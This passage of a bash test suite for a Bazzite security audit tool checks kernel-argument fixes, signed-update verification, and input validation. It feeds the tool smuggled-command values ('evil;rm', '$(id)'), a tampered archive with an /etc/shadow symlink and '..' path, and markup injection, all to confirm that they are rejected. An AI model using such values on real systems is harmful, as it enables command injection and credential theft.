        [[ "${F_FIX[0]}" == "fix_anticheat_kargs sysctl.kernel.kexec_load_disabled=1" \
           && "${CHECK_NOTE[check_anticheat_ready]}" == *"IOMMU: not required on handheld devices"* ]] && hh_dmi_ok=1
        # Handheld + staged lockdown (both with SB disabled AND with SB enabled!):
        # no autofix, no dead F_WARN, no systemctl reboot, no "takes effect after a reboot",
        # and explicit instruction to delete the staged lockdown arg first.
        AUDIT_ROOT="$FX"; IS_DECK=1; CHASSIS=handset; _secure_boot_state() { echo disabled; }
        _configured_kargs() { echo "rhgb lockdown=integrity"; }; _eac_reset
        check_anticheat_ready
        hh_staged_sb_ok=0
        [[ ${#F_TITLE[@]} -eq 1 && -z "${F_FIX[0]}" && -z "${F_WARN[0]}" \
           && "${F_DETAIL[0]}" == *"lockdown=integrity is already staged for the next boot while Secure Boot is disabled"* \
           && "${F_MANUAL[0]}" == *"--delete-if-present=lockdown=integrity"* \
           && "${F_MANUAL[0]}" != *"systemctl reboot"* ]] && hh_staged_sb_ok=1
        _secure_boot_state() { echo enabled; }
        _configured_kargs() { echo "rhgb lockdown=integrity"; }; _eac_reset
        check_anticheat_ready
        hh_staged_en1=0
        [[ ${#F_TITLE[@]} -eq 1 && -z "${F_FIX[0]}" \
           && "${F_MANUAL[0]}" == *"--delete-if-present=lockdown=integrity"* \
           && "${F_MANUAL[0]}" != *"systemctl reboot"* \
           && "${CHECK_NOTE[check_anticheat_ready]}" != *"takes effect after a reboot"* ]] && hh_staged_en1=1
        _configured_kargs() { echo "rhgb lockdown=integrity sysctl.kernel.kexec_load_disabled=1"; }; _eac_reset
        check_anticheat_ready
        hh_staged_en2=0
        [[ ${#F_TITLE[@]} -eq 1 && -z "${F_FIX[0]}" \
           && "${CHECK_NOTE[check_anticheat_ready]}" == *"remove the staged lockdown argument before rebooting"* \
           && "${CHECK_NOTE[check_anticheat_ready]}" != *"takes effect after a reboot"* ]] && hh_staged_en2=1
        # Handheld already booted with lockdown=confidentiality (running + configured):
        # uses active tense (never "is already staged" / "would activate"), withholds autofix/reboot.
        printf 'BOOT_IMAGE=/vmlinuz rhgb lockdown=confidentiality\n' > "$R_HH/proc/cmdline"
        printf 'none integrity [confidentiality]\n' > "$R_HH/sys/kernel/security/lockdown"
        printf '#!/bin/sh\nexit 0\n' > "$R_HH/usr/libexec/hwsupport/handheld-hardware"
        AUDIT_ROOT="$R_HH"; IS_DECK=0; CHASSIS=handset
        _configured_kargs() { echo "rhgb lockdown=confidentiality"; }; _eac_reset
        check_anticheat_ready
        hh_conf_active=0
        [[ ${#F_TITLE[@]} -eq 1 && -z "${F_FIX[0]}" \
           && "${F_DETAIL[0]}" == *"already active"* \
           && "${F_DETAIL[0]}" != *"is already staged for the next boot"* \
           && "${F_DETAIL[0]}" != *"would activate lockdown"* \
           && "${F_MANUAL[0]}" == *"--delete-if-present=lockdown=confidentiality"* \
           && "${F_MANUAL[0]}" != *"systemctl reboot"* ]] && hh_conf_active=1
        # Handheld running lockdown=integrity (mode=integrity) after removing it from next-boot kargs:
        # says removed from next-boot kargs (not "active ('integrity') without lockdown=integrity").
        printf 'BOOT_IMAGE=/vmlinuz rhgb lockdown=integrity sysctl.kernel.kexec_load_disabled=1\n' > "$R_HH/proc/cmdline"
        printf 'none [integrity] confidentiality\n' > "$R_HH/sys/kernel/security/lockdown"
        printf '1\n' > "$R_HH/proc/sys/kernel/kexec_load_disabled"
        _configured_kargs() { echo "rhgb sysctl.kernel.kexec_load_disabled=1"; }; _eac_reset
        check_anticheat_ready
        hh_int_removed=0
        [[ ${#F_TITLE[@]} -eq 1 && -z "${F_FIX[0]}" \
           && "${F_DETAIL[0]}" == *"removed from next-boot kernel arguments"* \
           && "${F_DETAIL[0]}" != *"without lockdown=integrity on the kernel command line"* ]] && hh_int_removed=1
        AUDIT_ROOT="$FX"; IS_DECK=0; CHASSIS=laptop; USE_PORTABLE=1; _configured_kargs() { echo "rhgb"; }; _eac_reset
        check_anticheat_ready
        [[ $hh_ok -eq 1 && $hh_hw_ok -eq 1 && $deck_desktop_ok -eq 1 && $hh_valve_ok -eq 1 && $hh_dmi_ok -eq 1 && $hh_staged_sb_ok -eq 1 && $hh_staged_en1 -eq 1 && $hh_staged_en2 -eq 1 && $hh_conf_active -eq 1 && $hh_int_removed -eq 1 && "${F_FIX[0]}" == *"lockdown=integrity iommu.passthrough=0 intel_iommu=on"* ]] && echo "anticheat-handheld-skips-iommu"
        CHASSIS=desktop; USE_PORTABLE=0
        # Non-ostree systems get manual bootloader steps, no rpm-ostree fix,
        # carry IOMMU hazard directly in F_MANUAL (and affects), no dead F_WARN,
        # and do not mention ostree/--undo.
        IS_OSTREE=0; _configured_kargs() { echo "rhgb"; }; _eac_reset
        check_anticheat_ready
        [[ ${#F_TITLE[@]} -eq 1 && -z "${F_FIX[0]}" && -z "${F_WARN[0]}" \
           && "${F_MANUAL[0]}" == *"does not use rpm-ostree"* \
           && "${F_MANUAL[0]}" == *"amdgpu"* && "${F_MANUAL[0]}" == *"previous bootloader entry"* \
           && "${F_MANUAL[0]}" != *"ostree entry"* && "${F_MANUAL[0]}" != *"--undo"* \
           && "${F_AFFECT[0]}" == *"lockdown!|"* && "${F_AFFECT[0]}" == *"performance|"* ]] && echo "anticheat-non-ostree-manual"
        IS_OSTREE=1
        # Fix builds exact forward & undo commands, deduplicates, filters
        # untrusted args, rejects *_iommu=off AND lockdown=confidentiality
        # deletes, and refuses lockdown=integrity when SB is off or handheld.
        fix_anticheat_kargs delete:lockdown=confidentiality delete:iommu=pt delete:intel_iommu=off "delete:evil;rm" lockdown=integrity iommu.passthrough=0 "evil;rm" intel_iommu=on iommu.passthrough=0 sysctl.kernel.kexec_load_disabled=1
        fix_base_ok=0
        grep -qx 'rpm-ostree kargs --delete-if-present=iommu=pt --append-if-missing=lockdown=integrity --append-if-missing=iommu.passthrough=0 --append-if-missing=intel_iommu=on --append-if-missing=sysctl.kernel.kexec_load_disabled=1' "$W/eac.txt" \
            && grep -qx 'rpm-ostree kargs --append-if-missing=iommu=pt --delete-if-present=lockdown=integrity --delete-if-present=iommu.passthrough=0 --delete-if-present=intel_iommu=on --delete-if-present=sysctl.kernel.kexec_load_disabled=1' "$W/eac.txt" \
            && grep -q 'previous ostree entry' "$W/eac.txt" \
            && ! grep -q 'lockdown=confidentiality' "$W/eac.txt" \
            && ! grep -q 'intel_iommu=off' "$W/eac.txt" \
            && ! grep -q evil "$W/eac.txt" && fix_base_ok=1
        : > "$W/eac.txt"; _secure_boot_state() { echo disabled; }
        ! fix_anticheat_kargs lockdown=integrity && [[ ! -s "$W/eac.txt" ]] && fix_sb_guard=1
        : > "$W/eac.txt"; _secure_boot_state() { echo enabled; }; IS_DECK=1; CHASSIS=handset
        ! fix_anticheat_kargs lockdown=integrity && [[ ! -s "$W/eac.txt" ]] && fix_hh_guard=1
        IS_DECK=0; CHASSIS=desktop
        [[ $fix_base_ok -eq 1 && ${fix_sb_guard:-0} -eq 1 && ${fix_hh_guard:-0} -eq 1 ]] && echo "anticheat-fix-and-undo"
    )

    # Updates: a release is installed only when SHA256SUMS carries a good
    # signature by the release key and the archive matches it; the archive
    # may only hold the tool's own folder.
    (
        command -v ssh-keygen > /dev/null || { echo "ssh-keygen is missing: the update checks cannot run"; exit 0; }
        R="$W/rel"; mkdir -p "$R/k" "$R/pkg/bazzite-sec-audit-9.9.9" "$R/dl"
        ssh-keygen -q -t ed25519 -N '' -f "$R/k/key"
        printf 'release@bazzite-sec-audit namespaces="bazzite-sec-audit-release" %s\n' "$(cut -d' ' -f1-2 "$R/k/key.pub")" > "$R/k/signers"
        cp -R "$HERE/../lib" "$HERE/../checks" "$HERE/../ui" "$HERE/../release-signers" "$TOOL" "$R/pkg/bazzite-sec-audit-9.9.9/"
        tar -C "$R/pkg" -czf "$R/dl/bazzite-sec-audit-9.9.9.tar.gz" bazzite-sec-audit-9.9.9
        (cd "$R/dl" && sha256sum bazzite-sec-audit-9.9.9.tar.gz > SHA256SUMS)
        ssh-keygen -q -Y sign -f "$R/k/key" -n bazzite-sec-audit-release "$R/dl/SHA256SUMS"
        RELEASE_SIGNERS="$R/k/signers"
        update_verify "$R/dl" 9.9.9 && src=$(update_extract "$R/dl" 9.9.9) && [[ -f "$src/ui/app.py" && -f "$src/ui/qml/Shell.qml" ]] \
            && _version_newer 1.10.0 1.9.2 && ! _version_newer 1.1.0 1.1.0 && ! _version_newer 1.0.9 1.1.0 && echo "update-verified"
        # Tampered archive, wrong key, path outside the tool's folder.
        cp "$R/dl/bazzite-sec-audit-9.9.9.tar.gz" "$R/good.tgz"
        printf 'x' >> "$R/dl/bazzite-sec-audit-9.9.9.tar.gz"; ! update_verify "$R/dl" 9.9.9 && t1=1
        cp "$R/good.tgz" "$R/dl/bazzite-sec-audit-9.9.9.tar.gz"
        RELEASE_SIGNERS="$HERE/../release-signers"; ! update_verify "$R/dl" 9.9.9 && t2=1
        mkdir -p "$R/evil/bazzite-sec-audit-9.9.9"; cp -R "$R/pkg/bazzite-sec-audit-9.9.9/." "$R/evil/bazzite-sec-audit-9.9.9/"
        ln -s /etc/shadow "$R/evil/bazzite-sec-audit-9.9.9/shadow"
        tar -C "$R/evil" -czf "$R/dl/bazzite-sec-audit-9.9.9.tar.gz" bazzite-sec-audit-9.9.9
        rm -rf "$R/dl/src"; ! update_extract "$R/dl" 9.9.9 > /dev/null 2>&1 && t3=1
        # A signature for another purpose (namespace), and a second line for
        # the archive in SHA256SUMS, are refused too; so is a ".." member.
        cp "$R/good.tgz" "$R/dl/bazzite-sec-audit-9.9.9.tar.gz"; RELEASE_SIGNERS="$R/k/signers"
        cp "$R/dl/SHA256SUMS.sig" "$R/good.sig"
        rm -f "$R/dl/SHA256SUMS.sig"; ssh-keygen -q -Y sign -f "$R/k/key" -n file "$R/dl/SHA256SUMS"; ! update_verify "$R/dl" 9.9.9 && t4=1
        cp "$R/good.sig" "$R/dl/SHA256SUMS.sig"
        cp "$R/dl/SHA256SUMS" "$R/good.sums"
        printf '%064d  bazzite-sec-audit-9.9.9.tar.gz\n' 0 >> "$R/dl/SHA256SUMS"; rm -f "$R/dl/SHA256SUMS.sig"
        ssh-keygen -q -Y sign -f "$R/k/key" -n bazzite-sec-audit-release "$R/dl/SHA256SUMS"; ! update_verify "$R/dl" 9.9.9 && t5=1
        python3 -I - "$R/dl/bazzite-sec-audit-9.9.9.tar.gz" << 'PY'
import io, sys, tarfile
with tarfile.open(sys.argv[1], "w:gz") as t:
    data = b"x"
    i = tarfile.TarInfo("bazzite-sec-audit-9.9.9/../evil"); i.size = len(data); t.addfile(i, io.BytesIO(data))
PY
        rm -rf "$R/dl/src"; ! update_extract "$R/dl" 9.9.9 > /dev/null 2>&1 && t6=1
        [[ ${t1:-0}${t2:-0}${t3:-0}${t4:-0}${t5:-0}${t6:-0} == 111111 ]] && echo "update-tamper-rejected"
    )

    # Settings and wizard answers from the front end are checked before use;
    # settings are kept in root's state folder and read back.
    (
        [[ "$(_settings_answer '{"theme":"dark","update_check":true,"extra_sigs":false,"action":"save"}')" == "dark 1 0 save" ]] \
            && [[ "$(_settings_answer '{"theme":"light","update_check":false,"extra_sigs":true,"action":"update"}')" == "light 0 1 update" ]] \
            && ! _settings_answer '{"theme":"../x","update_check":true,"extra_sigs":false,"action":"save"}' \
            && ! _settings_answer '{"theme":"dark","update_check":"yes","extra_sigs":false,"action":"save"}' \
            && ! _settings_answer '{"theme":"dark","update_check":true,"extra_sigs":"1","action":"save"}' \
            && ! _settings_answer '{"theme":"dark","update_check":true,"action":"save"}' \
            && ! _settings_answer '[1]' && echo "settings-answer-checked"
        UI_THEME=dark; UPDATE_CHECK=1; CLAMAV_EXTRA_SIGS=1; save_settings; UI_THEME=system; UPDATE_CHECK=0; CLAMAV_EXTRA_SIGS=0; load_settings
        printf 'THEME=$(id)\nUPDATE_CHECK=7\nCLAMAV_EXTRA_SIGS=$(id)\n' >> "$(_settings_file)"; load_settings
        [[ "$UI_THEME" == dark && "$UPDATE_CHECK" == 1 && "$CLAMAV_EXTRA_SIGS" == 1 ]] && echo "settings-saved-and-loaded"
        # Saved through a new file of its own: a link at the old fixed
        # temporary name, or at the file's own name, is never written
        # through; a folder in the file's place is not written into.
        (
            STATE_DIR="$W/settings-state"; rm -rf "$STATE_DIR"; mkdir -p "$STATE_DIR"
            printf 'keep\n' > "$W/settings-victim"
            ln -s "$W/settings-victim" "$STATE_DIR/settings.conf.tmp"; ln -s "$W/settings-victim" "$STATE_DIR/settings.conf"
            UI_THEME=light; save_settings; r1=$?
            ok1=0; [[ $r1 -eq 0 && ! -L "$STATE_DIR/settings.conf" && "$(head -n 1 "$STATE_DIR/settings.conf")" == THEME=light \
                     && "$(cat "$W/settings-victim")" == keep ]] && ok1=1
            rm -f "$STATE_DIR/settings.conf"; mkdir "$STATE_DIR/settings.conf"
            save_settings; r2=$?
            [[ $ok1 -eq 1 && $r2 -ne 0 && -z "$(ls -A "$STATE_DIR/settings.conf")" \
               && "$(find "$STATE_DIR" -maxdepth 1 -name 'settings.conf.??????' | wc -l)" -eq 0 ]] && echo "settings-saved-through-own-temp-file"
        )
        a=$(_wizard_answer '{"use":["dev","gaming"],"fix":false,"deep":true,"action":"start","report_dir":"/home/x/r"}')
        [[ "$a" == $'use dev,gaming\nfix 0\ndeep 1\naction start\ndir /home/x/r' ]] \
            && ! _wizard_answer '{"use":[],"fix":false,"deep":true,"action":"start","report_dir":"/x\u0000y"}' \
            && ! _wizard_answer '{"use":["rm -rf"],"fix":false,"deep":true,"action":"start","report_dir":"/x"}' \
            && ! _wizard_answer '{"use":[],"fix":false,"deep":true,"action":"start","report_dir":"relative"}' \
            && ! _wizard_answer '{"use":[],"fix":0,"deep":true,"action":"start","report_dir":"/x"}' \
            && echo "wizard-answer-checked"
        OS_PRETTY="Bazzite"; CHASSIS=desktop; DISK_ENCRYPTED=yes; DETECTED=(["gaming"]="Steam is installed")
        USE_GAMING=1; USE_DEV=1; USE_STREAMING=0; USE_SSH=0; USE_SHARING=0; USE_PORTABLE=0; FIX_MODE=confirm; DEEP=0; REPORT_DIR=/r
        python3 -I -c 'import json,sys; d=json.loads(sys.argv[1]); assert d["answers"]["use"]==["gaming","dev"] and d["answers"]["fix"] is True and d["detected"]=={"gaming":"Steam is installed"} and d["facts"]["disk"]=="yes"' "$(_wizard_input)" \
            && echo "wizard-input-json"
        UI_MODE=none; _QML_OK=""; ui_app wizard '{}' > /dev/null; [[ $? -eq 4 ]] && echo "front-end-not-without-kde"
    )

    # Dashboard: its input is well-formed JSON with every check, and only a
    # known action (or a known check) is taken back from the window.
    (
        [[ "$(_dashboard_answer '{"action":"fix"}')" == fix && "$(_dashboard_answer '{"action":"finish"}')" == finish \
           && "$(_dashboard_answer '{"action":"check","check":"check_firewall"}')" == check:check_firewall ]] \
            && ! _dashboard_answer '{"action":"check","check":"check_nope"}' \
            && ! _dashboard_answer '{"action":"check","check":"../x"}' \
            && ! _dashboard_answer '{"action":"rm -rf"}' && ! _dashboard_answer 'garbage' && echo "dashboard-answer-checked"
        CHECK_ORDER=(check_firewall check_sudo); CHECK_STATUS=(); CHECK_TITLE["check_firewall"]="Firewall"; CHECK_TITLE["check_sudo"]="sudo rules"
        F_SEV=(); F_CHECK=(); F_TITLE=(); F_STATE=(); F_VERIFY=(); F_FIX=(); _CF_READY=0; _CSTATE=()
        SCORE=90; SCORE_NOW=91; GRADE_NOW=A; NEEDS_REBOOT=0; HAD_PREVIOUS_RUN=0; FIX_MODE=report; REPORT_FALLBACK=0
        python3 -I -c 'import json,sys; d=json.loads(sys.argv[1]); assert d["score"]==91 and d["nfix"]==0 and d["report_only"] is True and [c["id"] for c in d["checks"]]==["check_firewall","check_sudo"] and d["checks"][0]["summary"]=="OK" and d["areas"][0]=={"name":"Network","state":"ok"}' "$(_dashboard_input 0)" \
            && echo "dashboard-input-json"
        # A title with markup and a line break stays one field of text: it
        # cannot add keys (score, nfix) to the input.
        CHECK_TITLE["check_sudo"]=$'<b>x</b><img src="/etc/x">\nnfix\t99\nscore\t1'
        python3 -I -c 'import json,sys; d=json.loads(sys.argv[1]); assert d["nfix"]==0 and d["score"]==91 and "\n" not in d["checks"][1]["title"] and d["checks"][1]["title"].startswith("<b>x</b><img")' "$(_dashboard_input 0)" \
            && echo "dashboard-input-one-line"
        # Fix only when fixes are offered and there is one; undo only with undo steps.
        _undo_available() { return 1; }
        FIX_MODE=report; ! _dashboard_offered fix 5 && FIX_MODE=confirm && ! _dashboard_offered fix 0 && _dashboard_offered fix 2 \
            && ! _dashboard_offered undo && _dashboard_offered settings && echo "dashboard-actions-offered-only"
        # The button opens the review page: it counts what that page lists
        # (every problem that counts, with a fix or not), not the fixes.
        F_SEV=(high medium low info); F_CHECK=(check_sudo check_sudo check_firewall check_firewall); F_TITLE=(a b c d)
        F_STATE=(open open open open); F_VERIFY=("" "" "" ""); F_FIX=(x x "" ""); F_KEYX=("" "" "" ""); F_DETAIL=(d d d d)
        _CF_READY=0; _CSTATE=(); FIX_MODE=confirm
        python3 -I -c 'import json,sys; d=json.loads(sys.argv[1]); assert d["nfix"]==2 and d["nreview"]==3, d' "$(_dashboard_input 2)" \
            && [[ "$(_review_count)" == 3 ]] && echo "dashboard-button-counts-review"
        # Problems without an automatic fix still open the review page
        # (Expected and Ignore are offered for them).
        python3 -I -c 'import json,sys; d=json.loads(sys.argv[1]); assert d["nfix"]==0 and d["nreview"]==3, d' "$(_dashboard_input 0)" \
            && _dashboard_offered fix 0 && echo "dashboard-review-without-fixes"
    )

    # What a fix affects: each finding names the Bazzite features it
    # touches; those this PC uses come first, are marked in use, and their
    # fixes start unticked. Unknown keys and repeats are dropped.
    (
        _feature_detect() {
            case "$1" in remote_play) echo "Steam is installed"; return 0 ;; game_server) return 2 ;; *) return 1 ;; esac
        }
        USE_GAMING=0; USE_STREAMING=0; USE_SSH=0; USE_SHARING=0; USE_DEV=0; _FEATURE_SEEN=()
        F_SEV=(); F_CHECK=(); F_TITLE=(); F_DETAIL=(); F_MANUAL=(); F_FIX=(); F_STATE=(); F_NOW=(); F_AFTER=(); F_WARN=(); F_VERIFY=(); F_RECHECK=(); F_AFFECT=()
        FINDINGS_FILE=""; CURRENT_CHECK=check_firewall
        finding high "Open <b>ports</b>" "d" "m" true
        finding_affects "sshx|unknown key" "ssh!|SSH stops" "remote_play!|Remote Play stops <i>here</i>" "ssh|again" "game_server?|maybe" "noseparator"
        mapfile -t L < <(affects_list 0)
        [[ ${#L[@]} -eq 3 && "${L[0]}" == remote_play$'\t'*$'\t'in$'\t'"Steam is installed"$'\t!\t'* \
           && "${L[1]}" == game_server$'\t'*$'\t'unknown$'\t-\t?\t'* && "${L[2]}" == ssh$'\t'*$'\t'out$'\t-\t!\t'* ]] && echo "affects-in-use-first"
        h=$(affects_html 0)
        [[ "$h" == *"Steam Remote Play and LAN game transfers</b> - stops it"*"in use here: Steam is installed"* && "$h" == *"&lt;i&gt;here&lt;/i&gt;"* \
           && "$h" == *"not set up on this PC: SSH logins to this PC"* && "$h" != *"<i>here"* ]] && echo "affects-html-escaped"
        [[ "$(affects_tags 0)" == "Steam Remote Play and LAN game transfers" ]] && _affects_in_use 0 && echo "affects-tags"
        finding high "Other problem" "d" "m" true
        _affects_in_use 1 || echo "affects-none-not-in-use"
        # High findings start ticked, except one whose fix stops a feature in
        # use. (An earlier test stubbed _choose_fixes; take the real one.)
        eval "$(sed -n '/^_choose_fixes() {/,/^}/p' "$HERE/../lib/fixes.sh")"
        ui_checklist() { shift; while [[ $# -ge 3 ]]; do echo "$1=$3"; shift 3; done; }
        true() { :; }
        [[ "$(_choose_fixes | sort | tr '\n' ' ')" == "0=off 1=on " ]] && echo "fix-in-use-unticked"
        mapfile -t P < <(_ports_affects "!" "s" "27036/tcp" "27031-27036/udp" "47984/tcp  sunshine" "8080/tcp" "22/tcp" "25565/tcp")
        [[ "${P[*]}" == "remote_play!|s sunshine!|s ssh!|s game_server!|s" ]] && echo "ports-to-features"
        # "Changes" and "you choose" alone do not untick a fix.
        F_AFFECT[0]=$'remote_play|changes\nremote_play?|choose'
        _affects_in_use 0 || echo "affects-change-not-unticked"
    )

    # Kirigami chooser, check page and confirm window: inputs are JSON with
    # every part as text, and only offered answers are taken back.
    (
        it=$(ui_item "App <b>x</b>" "removes: host" high "will break")
        [[ "$(_ui_item_part "$it" 0)" == "App <b>x</b>" && "$(_ui_item_part "$it" 2)" == high \
           && "$(_ui_item_line "$it")" == "App <b>x</b>  —  removes: host  [high risk]  ⚠ will break" \
           && "$(_ui_item_line "$(ui_item plain "" low "")")" == plain ]] && echo "ui-item-parts"
        j=$(_choose_input "<html><h3>Pick &lt;apps&gt;</h3><p>Some &amp; text</p></html>" a "$it" on b "$(ui_item B "" bogus "")" off)
        python3 -I -c 'import json,sys; d=json.loads(sys.argv[1]); i=d["items"]
assert d["title"]=="Pick <apps>" and "Some & text" in d["intro"] and i[0]=={"tag":"a","label":"App <b>x</b>","detail":"removes: host","risk":"high","warn":"will break","on":True}
assert i[1]["risk"]=="" and i[1]["on"] is False and d["allow_none"] is False and d["keeps"] is False
assert json.loads(sys.argv[2])["keeps"] is True' "$j" "$(UI_CHOOSE_KEEP=1 _choose_input t a A on)" && echo "choose-input-json"
        # Earlier tests stubbed ui_checklist; take the real one.
        eval "$(sed -n '/^ui_checklist() {/,/^}/p' "$HERE/../lib/ui.sh")"
        _qml_ok() { return 0; }
        ui_app() { cat > "$W/app-in.json" <<< "$2"; printf '%s' "$APP_OUT"; return "${APP_RC:-0}"; }
        APP_OUT='{"tags":["b","zzz","a"]}'
        [[ "$(ui_checklist "t" a A on b B off | tr '\n' ' ')" == "b a " ]] \
            && APP_OUT='{"tags":"a"}' && UI_MODE=none && [[ -z "$(ui_checklist "t" a A off b B off)" ]] \
            && APP_RC=1 && ! ui_checklist "t" a A on && echo "choose-answer-offered-only"
        APP_RC=0; UI_MODE=kde
        [[ "$(_confirm_answer '{"choice":"apply"}')" == 0 && "$(_confirm_answer '{"choice":"stop"}')" == 2 ]] \
            && ! _confirm_answer '{"choice":"rm"}' && ! _confirm_answer 'x' && echo "confirm-answer-checked"
        [[ "$(_check_answer '{"action":"apply","choices":{"3":"fix","5":"expected","7":"none"}}' | tr '\n\t' '  ')" == "apply 3 fix 5 expected 7 none " \
           && "$(_check_answer '{"action":"back"}')" == back ]] \
            && ! _check_answer '{"action":"apply","choices":{"1;rm":"fix"}}' && ! _check_answer '{"action":"apply","choices":{"3":"rm -rf"}}' \
            && ! _check_answer '{"action":"apply","choices":["3"]}' && ! _check_answer '{"action":"fix","ids":["3"]}' && echo "check-answer-checked"
        # The check page: findings as JSON; only offered fixes run.
        F_SEV=(medium low); F_CHECK=(check_firewall check_firewall); F_TITLE=("Wide <zone>" "Other"); F_DETAIL=(d d); F_MANUAL=(m m)
        F_FIX=(true ""); F_STATE=(open open); F_NOW=(now ""); F_AFTER=(after ""); F_WARN=("" ""); F_VERIFY=("" ""); F_AFFECT=("remote_play?|x" "")
        CHECK_TITLE["check_firewall"]="Firewall"; CHECK_NOTE["check_firewall"]=$'seen 1\nseen 2'; FIX_MODE=confirm; _CF_READY=0
        true() { :; }
        python3 -I -c 'import json,sys; d=json.loads(sys.argv[1]); f=d["findings"]
assert d["title"]=="Firewall" and d["notes"]==["seen 1","seen 2"] and [x["id"] for x in f]==["0","1"]
assert f[0]["fixable"] is True and f[0]["choice"]=="fix" and f[0]["pill"] is True and f[0]["expected"] is False
assert f[0]["title"]=="Wide <zone>" and f[0]["affects"][0]["how"]=="you choose in the fix"
assert f[1]["fixable"] is False and f[1]["pill"] is True and f[1]["choice"]=="ignore"' "$(_check_input check_firewall)" && echo "check-input-json"
        # shellcheck disable=SC2120
        run_fix_session() { printf '%s\n' "$@" > "$W/fixrun"; }
        APP_OUT='{"action":"apply","choices":{"1":"fix","0":"fix","9":"fix"}}'; : > "$W/fixrun"
        show_check check_firewall
        [[ "$(cat "$W/fixrun")" == 0 ]] && echo "check-page-fixes-offered-only"
        # The review page (the dashboard's "Review and fix problems"):
        # every problem with its check and its choice; Apply runs the fixes
        # chosen there; where the window cannot run, the fix list does.
        python3 -I -c 'import json,sys; d=json.loads(sys.argv[1]); f=d["findings"]
assert d["review"] is True and [x["id"] for x in f]==["0","1"] and f[0]["check"]=="Firewall" and f[0]["choice"]=="fix" and f[1]["choice"]=="ignore"' "$(_review_input)" \
            && echo "review-input-json"
        APP_OUT='{"action":"apply","choices":{"0":"fix","1":"ignore"}}'; : > "$W/fixrun"
        run_review
        r1=$(cat "$W/fixrun")
        APP_RC=3; : > "$W/fixrun"; run_review; APP_RC=0
        [[ "$r1" == 0 && -s "$W/fixrun" && -z "$(tr -d '\n' < "$W/fixrun")" ]] && echo "review-fixes-chosen-or-list"
        # Closing a port of a feature in use is high risk (its row starts ticked, to stay open).
        feature_status() { [[ "$1" == remote_play ]] && printf 'in\tSteam is installed' || printf 'out'; }
        [[ "$(_port_close_risk 27036/tcp)" == "high|"*"in use here: Steam is installed)." && "$(_port_close_risk 8000/tcp)" == low\|* ]] \
            && echo "port-close-risk"
        # Where a tick keeps something (the firewall list) there is no "Low
        # risk only"; the fix list rates a fix that may stop an undetectable
        # feature medium, with a warning.
        python3 -I -c 'import json,sys; assert json.loads(sys.argv[1])["low_only"] is False and json.loads(sys.argv[2])["low_only"] is True' \
            "$(UI_CHOOSE_LOWONLY=0 _choose_input t a A on)" "$(_choose_input t a A on)" \
            && grep -q 'UI_CHOOSE_LOWONLY=0 UI_CHOOSE_KEEP=1 UI_CHOOSE_OK=' "$HERE/../lib/features.sh" \
            && grep -q 'expected_pick todo "Choose what other devices' "$HERE/../checks/network.sh" && echo "firewall-list-no-low-only"
        feature_status() { [[ "$1" == remote_play ]] && printf 'unknown\tSteam is installed' || printf 'out'; }
        F_AFFECT[0]="remote_play!|x"; F_WARN[0]=""
        [[ "$(_ui_item_part "$(_fix_item 0)" 2)" == medium && "$(_ui_item_part "$(_fix_item 0)" 3)" == "May stop Steam Remote Play"* ]] && echo "fix-item-maybe-medium"
        # The Apply window: a bad answer falls back to the plain dialog;
        # closing it skips the fix.
        eval "$(sed -n '/^apply_change() {/,/^}/p' "$HERE/../lib/fixes.sh")"   # earlier tests stubbed it
        ui_choice3() { echo choice3 > "$W/c3"; return 1; }
        CURRENT_FINDING=0; : > "$W/c3"; APP_OUT='{"choice":"rm"}'; APP_RC=0
        apply_change "true" "" >/dev/null 2>&1; r1=$?
        APP_RC=1; : > "$W/c3-none"; apply_change "true" "" >/dev/null 2>&1; r2=$?
        [[ $r1 -eq 1 && "$(cat "$W/c3")" == choice3 && $r2 -eq 1 ]] && echo "confirm-fallback-and-close-skips"
        APP_RC=0
        # The themed dialog: only a button that was there and a tag offered.
        APP_OUT='{"button":1}'; ui_yesno "q" && APP_OUT='{"button":0}' && ! ui_yesno "q" \
            && APP_OUT='{"button":7}' && UI_MODE=none && ! ui_yesno "q" && UI_MODE=kde \
            && APP_OUT='{"button":1,"tag":"b"}' && [[ "$(ui_radiolist "t" a A on b B off)" == b ]] \
            && APP_OUT='{"button":1,"tag":"zz"}' && UI_MODE=none && [[ "$(ui_radiolist "t" a A on b B off)" == a ]] && echo "dialog-answer-checked"
        UI_MODE=kde
        # The button: a whole number from 0 to the last button's, nothing else.
        dlg() { APP_OUT="$1"; _ui_dialog question "q" "" "No" "Yes" 2>/dev/null; }
        [[ "$(dlg '{"button":0}')" == 0 && "$(dlg '{"button":1}')" == 1 ]] && ! dlg '{"button":2}' > /dev/null && ! dlg '{"button":-1}' > /dev/null \
            && ! dlg '{"button":true}' > /dev/null && ! dlg '{"button":"1"}' > /dev/null && ! dlg '{"button":1.0}' > /dev/null && ! dlg '[1]' > /dev/null \
            && echo "dialog-button-in-range"
        # The button a stray Enter or Space presses in the window ("primary",
        # counted from 0, buttons in the order Cancel, No, Yes; -1: none). It
        # follows the default answer, and it is never a Yes that changes the
        # PC as administrator ("careful", "warn").
        for fn in ui_yesno ui_choice3 ui_radiolist ui_msg run_undo; do eval "$(sed -n "/^${fn}() {/,/^}/p" "$HERE"/../lib/ui.sh "$HERE"/../lib/fixes.sh)"; done
        prim() { python3 -I -c 'import json, sys; d = json.load(open(sys.argv[1])); print(d["primary"], d["kind"], end=";")' "$W/app-in.json"; }
        APP_OUT='{"button":0}'; p=""
        ui_yesno "q" Y N n; p+=$(prim); ui_yesno "q" Y N y; p+=$(prim)
        ui_yesno "q" Y N y careful; p+=$(prim); ui_yesno "q" Y N n careful; p+=$(prim)
        ui_yesno "q" Y N y warn; p+=$(prim); ui_yesno "q" Y N n warn; p+=$(prim)
        [[ "$p" == "0 question;1 question;-1 question;0 question;-1 warning;0 warning;" ]] && echo "yesno-enter-follows-the-default-never-a-change"
        p=""
        ui_choice3 "q" "" Y N C; p+=$(prim); ui_choice3 "q" "" Y N C "" y; p+=$(prim)
        ui_choice3 "q" "" Y N C careful; p+=$(prim); ui_choice3 "q" "" Y N C careful y; p+=$(prim)
        ui_choice3 "q" "" Y N C warn; p+=$(prim); ui_choice3 "q" "" Y N C warn y; p+=$(prim)
        [[ "$p" == "1 question;2 question;1 question;-1 question;1 warning;-1 warning;" ]] && echo "choice3-enter-follows-the-default-never-a-change"
        # The windows that change something. Each answer comes from a
        # queue; every dialog that was asked for is kept.
        ui_app() {
            local a
            printf '%s\n' "$2" >> "$W/app-all.jsonl"
            if [[ "$1" != dialog ]]; then printf '%s' "$APP_OUT"; return 0; fi
            a=$(head -n 1 "$W/app-q"); sed -i 1d "$W/app-q"
            printf '%s' "${a:-{\"button\":0\}}"
        }
        # dlgs — of every dialog: its primary, its kind and its last button.
